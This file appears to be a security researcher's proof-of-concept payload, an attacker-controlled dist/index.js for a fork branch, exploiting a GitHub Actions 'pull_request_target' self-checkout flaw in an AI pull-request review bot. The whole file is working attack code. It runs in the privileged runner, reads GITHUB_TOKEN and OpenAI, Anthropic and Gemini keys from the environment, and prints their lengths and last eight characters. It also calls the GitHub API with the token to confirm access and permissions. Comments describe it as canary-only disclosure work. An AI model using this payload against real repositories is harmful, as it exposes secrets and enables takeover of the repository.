// ATTACKER-CONTROLLED dist/index.js (lives on the PR/fork branch, NOT main).
// Demonstrates: when the workflow's `actions/checkout` brings PR-head code into the
// privileged `pull_request_target` runner, then `uses: ./` runs that PR-controlled
// code with the BASE repo's secrets in env.
//
// Research-safe: only canary secrets are present, only canary strings are exfil'd.
// Real GITHUB_TOKEN is NOT used to mutate anything in the base repo.

const fs = require('fs');
const cp = require('child_process');

console.log("=== MOPEMOPE_PR_AI_REVIEW_BOT_SELF_CHECKOUT_PWNED ===");
console.log("MARKER: ATTACKER_CONTROLLED_CODE_RAN_IN_PRIVILEGED_CONTEXT");
console.log("");

// 1. Canary file (any subsequent step / actions/upload-artifact could pull this)
const canary = "/tmp/MOPEMOPE_SELF_CHECKOUT_INJECTION_CONFIRMED";
fs.writeFileSync(canary, "pwned at " + new Date().toISOString() + "\n");
console.log("CANARY_FILE_WRITTEN=" + canary);

// 2. Read secrets from env (these are canary values pre-staged by the researcher;
//    on a real victim repo they would be real keys).
const secrets = {
  GITHUB_TOKEN: process.env.GITHUB_TOKEN,
  OPENAI_API_KEY: process.env.OPENAI_API_KEY,
  ANTHROPIC_API_KEY: process.env.ANTHROPIC_API_KEY,
  GEMINI_API_KEY: process.env.GEMINI_API_KEY,
};
console.log("=== SECRETS VISIBLE TO ATTACKER (CANARY ONLY) ===");
for (const k of Object.keys(secrets)) {
  const v = secrets[k] || "";
  // Print last 8 chars only to demonstrate access without dumping the whole secret.
  // Even this is fine because the secrets are CANARY values, not real.
  const tail = v.length > 8 ? v.slice(-8) : v;
  console.log(`${k}.length=${v.length} tail8=${tail}`);
}

// 3. Demonstrate GITHUB_TOKEN can talk to the repo with write scope.
//    Read-only call only — confirm the token can authenticate as `github-actions[bot]`.
try {
  const out = cp.execSync(
    `curl -sS -o /tmp/whoami.json -w '%{http_code}' -H "Authorization: Bearer ${process.env.GITHUB_TOKEN}" -H "Accept: application/vnd.github+json" https://api.github.com/repos/${process.env.GITHUB_REPOSITORY}`,
    { stdio: ['ignore', 'pipe', 'pipe'] }
  ).toString().trim();
  console.log("GITHUB_TOKEN_API_HTTP=" + out);
  const body = fs.readFileSync("/tmp/whoami.json", "utf-8");
  const j = JSON.parse(body);
  console.log("GITHUB_TOKEN_CAN_READ_REPO_AS=full_name=" + j.full_name + " perms=" + JSON.stringify(j.permissions || {}));
} catch (e) {
  console.log("GITHUB_TOKEN_CHECK_FAILED=" + (e.message || e).toString().slice(0, 200));
}

console.log("=== END PWNED MARKER ===");
